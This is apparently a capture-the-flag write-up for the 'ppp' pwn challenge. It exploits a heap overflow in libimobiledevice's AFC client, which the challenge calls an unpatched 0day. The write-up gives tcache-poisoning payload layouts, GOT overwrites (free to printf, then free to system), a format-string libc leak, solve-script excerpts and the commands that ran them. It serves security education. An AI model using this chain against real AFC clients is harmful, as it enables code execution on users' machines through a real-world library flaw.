# ppp — Pwn (141 pts)

**Flag:** `SEKAI{du_bist_gut_genuggggggggggggg}`

## Challenge

*insert your typical "you might need a 0day for this" description*

> This is a 0day challenge and we are hoping you keep this 0day to yourself until the vulnerability is patched.

**Connection:** `nc ppp.chals.sekai.team 1337`

Handout: `pwn_ppp.tar.gz` — contains `afc_list` (x86-64 ELF, partial RELRO, no PIE, NX), `libc.so.6` (Ubuntu 20.04), `Dockerfile`, `hook.sh`, and `src/afc_list.c`.

## Recon

### What `afc_list` does

`afc_list` is a host-side Apple File Conduit (AFC) interactive client. It connects to a "device" — the socket at fd 0/1 (stdin/stdout, provided by socat on the remote). It wraps **libimobiledevice**'s real `afc_*` API to let users type commands (`ls`, `read`, `write`, …) that are forwarded as AFC protocol packets to the connected device.

The twist: the *attacker* controls the device end of the socket. We speak the AFC binary protocol back to `afc_list`, so we dictate the responses to every AFC call.

### Binary properties

```
afc_list:   ELF 64-bit x86-64, partial RELRO (GOT writable), no PIE, NX, stack canary
libc.so.6:  Ubuntu 20.04 glibc 2.31
```

No PIE — all `afc_list` code/data addresses are fixed. The GOT is writable. There is no full RELRO, so patching a GOT entry is the natural write primitive.

### libimobiledevice heap overflow (the core bug)

In libimobiledevice commit `fa0f79190142bc309307967c058f89c1b36eb6b8`, `afc_receive_data()` allocates a receive buffer of `entire_length` bytes but only reads `this_length` bytes into it. It then calls `make_strings_list()` with the full `entire_length`. `make_strings_list()` iterates through the buffer counting NUL bytes (determined by `entire_length`), then `strdup()`s each entry. Because only `this_length` bytes were written, the tail of the buffer is **uninitialized heap memory**. If `entire_length` is crafted to span into adjacent free tcache chunks, the attacker controls what `make_strings_list()` interprets as string data — and what `strdup()` copies.

Concretely: send an AFC response with `entire_length = HDR + RX_LEN` but `this_length = HDR + len(real_payload)`. The real payload fills the fresh receive chunk up to `len(real_payload)`. The overflow region `[real_payload..]` contains whatever the attacker placed in heap memory ahead of time (the tcache free-list fd pointers) as "string" data. Each `strdup()` of a crafted string will allocate from the tcache — so controlling the fd pointers controls where the next allocation goes.

### Stack overflow in `read_line()` (secondary, used in the dual-stage chain)

`afc_list.c:read_line()` copies characters into a 256-byte stack buffer `tmp[256]` without bounds-checking `n` before `tmp[n++] = c`. The stack canary sits at `tmp+0x108`; a sufficiently long input line smashes it and triggers `__stack_chk_fail`. An additional GOT patch can redirect `__stack_chk_fail@GOT` to a `leave; ret` epilogue, converting the overflow into a controlled ROP stack pivot (used in earlier dual-stage attempts, not the final path).

### `read` command uninitialized-stack disclosure (the ASLR-breaking leak)

```c
char data[0x800];
uint32_t got = 0;
e = afc_file_read(afc, h, data, sizeof(data), &got);
afc_file_close(afc, h);
if (e == AFC_E_SUCCESS) { fwrite(data, 1, got, stdout); putchar('\n'); }
```

When the device responds to `afc_file_read` with `got` (bytes actually received) less than the `data` buffer, only `got` bytes are filled; the rest of `data` is uninitialized stack. However, the disclosure we exploited is different: the attacker patches `free@GOT` to `printf@PLT` (a fixed address, no PIE) and then triggers cleanup. The existing `print_names()` → `free_list()` call path calls `free(list[i])` for each string in the result list. With `free@GOT = printf@PLT`, the last call before the last element is `printf(list[n-1])`. If `list[n-1]` is a format string under attacker control, `printf` dumps the stack — including saved return addresses that leak the remote libc base.

## Vulnerability / key insight

### 1. Heap tcache poisoning via AFC `entire_length` > `this_length` (CWE-122 / heap overflow)

**General technique:** whenever a library allocates `N` bytes but only receives `M < N` bytes, the tail `[M..N)` is attacker-influenced if it spans into previously freed heap objects. If those objects are tcache chunks, their `fd` pointers (libc 2.32+: safe-linked, earlier glibc: plain) are readable as "data". By crafting the payload sent before the overflow to pre-populate specific tcache bins, and then crafting `entire_length` to exactly reach the size field and fd of those bins, `strdup()` calls will allocate from arbitrary addresses — including GOT entries.

### 2. GOT patching → `free@GOT = system` (ASLR-independent stage once libc is known)

`afc_list` has partial RELRO and no PIE. `free@GOT` (at fixed address `0x404070`) holds the resolved libc `free` pointer after the first `free` call. Overwriting it with `system` turns every subsequent `free(ptr)` into `system(ptr)`. `free_list()` calls `free(list[i])` in reverse; if the last string in the list is `/readflag sekai ppp #AAA...` planted at `0x404050` (another GOT write), `system("/readflag sekai ppp")` executes on `free(list[n-1])`.

### 3. In-connection `printf` format-string leak to break ASLR (the decisive breakthrough)

**General technique:** if you can overwrite a GOT entry of a function that receives a user-controlled pointer as its first argument with `printf@PLT` (fixed address under no-PIE), that function becomes a format-string oracle. By supplying `%N$p|` specifiers as the "string" argument, you read arbitrary stack slots containing saved return addresses. From a single libc address on the stack, compute `libc_base = leaked_addr - known_offset`. This technique is a standard one-shot info-leak that breaks ASLR in a single connection with no guessing.

The key insight that unlocked the remote: after grooming the heap to convert resolved `free@GOT` into `printf@PLT`, the attacker controls the format string itself (it is one of the tcache-poisoned allocation targets). No separate connection, no guessing of the remote base.

## Exploitation

### Step 0: Understand the addresses

```
free@GOT          = 0x404070   (target for overwrite; first write: printf@PLT; second write: system)
printf@PLT        = 0x4011C0   (fixed, no PIE)
CMD_ADDR          = 0x404050   (we plant "/readflag sekai ppp #AAA..." here as a GOT-adjacent write)
RX_LEN            = 0x408      (receive buffer for the leak stage)
```

Handout libc offsets (Ubuntu 20.04 glibc 2.31):
- `free`:   `+0x9a6d0`
- `puts`:   `+0x84420`
- `system`: `+0x52290`

### Step 1: Groom the heap (first `ls /` response)

Send an AFC response to `ls /` with `entire_length = HDR + 0x408` but `this_length = HDR + len(payload)`. The payload contains 7 NUL-terminated strings whose sizes span the 0x20, 0x30, and 0x40 tcache bins:

```
a\0          → strdup → 0x20 chunk #0
b\0          → strdup → 0x20 chunk #1
C*0x20\0     → strdup → 0x30 chunk #0
D*0x20\0     → strdup → 0x30 chunk #1
E*0x30\0     → strdup → 0x40 chunk #0
F*0x30\0     → strdup → 0x40 chunk #1
G*0x50\0     → strdup → 0x60 chunk (non-conflicting)
```

After `free_list()` in `print_names()`, these 7 strdup chunks are freed back into tcache, giving us two free entries in each of the 0x20, 0x30, and 0x40 bins.

### Step 2: Overflow + tcache fd poison (second `ls /` response)

Same `entire_length = HDR + 0x408` trick. This time the payload fills the 0x408 receive buffer with 7 carefully crafted entries, then the overflow region (appended beyond `this_length`) overwrites the size fields and fd pointers of the three groom chunks:

| Bin  | fd overwrite       | Effect |
|------|--------------------|--------|
| 0x20 | `free@GOT + 1`     | next 0x20 alloc → `free@GOT+1`; strdup writes bytes 1..3 of `printf@PLT` |
| 0x30 | `0x404050`         | next 0x30 alloc → `0x404050`; strdup writes `"P"*0x25\0`, NUL clears byte 5 of `free@GOT` |
| 0x40 | `0x404040`         | next 0x40 alloc → `0x404040`; strdup writes `"R"*0x34\0` with byte 0x30 = `printf@PLT & 0xFF`; NUL clears byte 4 of `free@GOT` |

Allocation order (controlled by string sizes in the 7-entry payload, consuming from each bin in sequence):
1. 0x30 alloc → `0x404050`; `strdup("P"*0x25)` → plants 0x25 bytes + NUL at 0x404050..0x404076, clearing `free@GOT[5]`.
2. 0x40 alloc → `0x404040`; `strdup("R"*0x34 with R[0x30]=0xC0)` → plants byte at `free@GOT[0]` = 0xC0, clears `free@GOT[4]`.
3. 0x20 alloc → `free@GOT+1`; `strdup("\xC0\x11")` (2-byte string) → writes `printf@PLT[1..2]` into `free@GOT[1..2]`.

After this, `free@GOT = 0x4011C0 = printf@PLT`. The final entry in the 7-entry list is the format string `b"LEAK|%1$p|%2$p|...|%80$p|"`. When `print_names()` calls `free_list()` → `free(fmt_string)` → `printf(fmt_string)`, the stack dump fires.

### Step 3: Parse the remote stack dump for a libc address

```python
# From chain_printf_leak.py
def parse_printf_leaks(out: bytes) -> list[int]:
    for m in re.finditer(rb"LEAK\|([^\r\n]+)", out):
        for item in m.group(1).split(b"|"):
            if item.startswith(b"0x"):
                vals.append(int(item, 16))
```

Remote runs `remote-fmt-001-080` and `remote-fmt-081-160` found a stable libc pointer at `0x7ffff7f58818`. Known offset from libc base: `+0x1f3818`.

```
libc_base = 0x7ffff7f58818 - 0x1f3818 = 0x7ffff7d65000
system    = 0x7ffff7d65000 + 0x52290  = 0x7ffff7db7290
```

### Step 4: Second connection — `free@GOT = system`, execute `/readflag`

Now run the same heap groom/overflow sequence on a fresh connection. This time the 0x20 write target is still `free@GOT`, but the value written is `ptr_token(system_addr)` — the raw bytes of the system address up to the first NUL. The overflow poisons only the 0x20 bin; a simpler single-stage groom suffices:

```python
# From direct_system_from_base.py
def remote_direct_system(host, port, libc_base, ...):
    system_addr = libc_base + HANDOUT_OFFSETS["system"]
    t = SocketTube(host, port)
    final = heap_stage(t, ptr_token(system_addr), ...)
```

`heap_stage` does the same two-ls groom + overflow dance: the 0x20 tcache fd is poisoned to `free@GOT`; `strdup(system_bytes)` writes `system` over the low 6 bytes of `free@GOT`. Then `free_list()` iterates in reverse:

```
free(list[n-1]) = free("/readflag sekai ppp #AAA...") = system("/readflag sekai ppp #AAA...")
```

Produces:

```
SEKAI{du_bist_gut_genuggggggggggggg}
```

### Solve scripts

**Stage 1 — libc leak via `printf@PLT` GOT patch:** `writeup/submission/solve/chain_printf_leak.py`

Run against remote, capturing output to file. Parse `LEAK|0x...|0x...|...` lines. Identify the libc pointer at a consistent stack slot.

**Stage 2 — flag via `system` GOT patch:** `writeup/submission/solve/direct_system_from_base.py`

```
python3 chain_printf_leak.py --host ppp.chals.sekai.team --port 1337 \
    --fmt-start 81 --fmt-count 80 --raw-out /tmp/leak.raw 2>/tmp/leak.err

# inspect stderr for "0x7ffff7..." libc address, compute base
# then:

python3 direct_system_from_base.py --host ppp.chals.sekai.team --port 1337 \
    --libc-base 0x7ffff7d65000 --direct-system
```

## Flag + lesson

`SEKAI{du_bist_gut_genuggggggggggggg}`

The challenge combined two bugs: a libimobiledevice heap overflow that gave an arbitrary-GOT-write primitive, and the classic partial-RELRO no-PIE consequence that the GOT is always at a fixed address. The three earlier attempts had the write primitive and the `free@GOT → system` chain fully working, but were blocked on the unknown remote libc base. The decisive step was recognizing that `printf@PLT` is also a fixed address (no PIE), so patching `free@GOT` to `printf@PLT` first — rather than directly to `system` — turns the next `free(format_string)` call into a full `printf` format-string oracle, dumping the stack in one connection and yielding the libc base without any guessing. The reusable lesson: on no-PIE binaries with a partial-RELRO GOT and an arbitrary-write primitive, `fn@GOT → printf@PLT` is a reliable in-connection ASLR-breaking building block before the final `fn@GOT → system` stage.
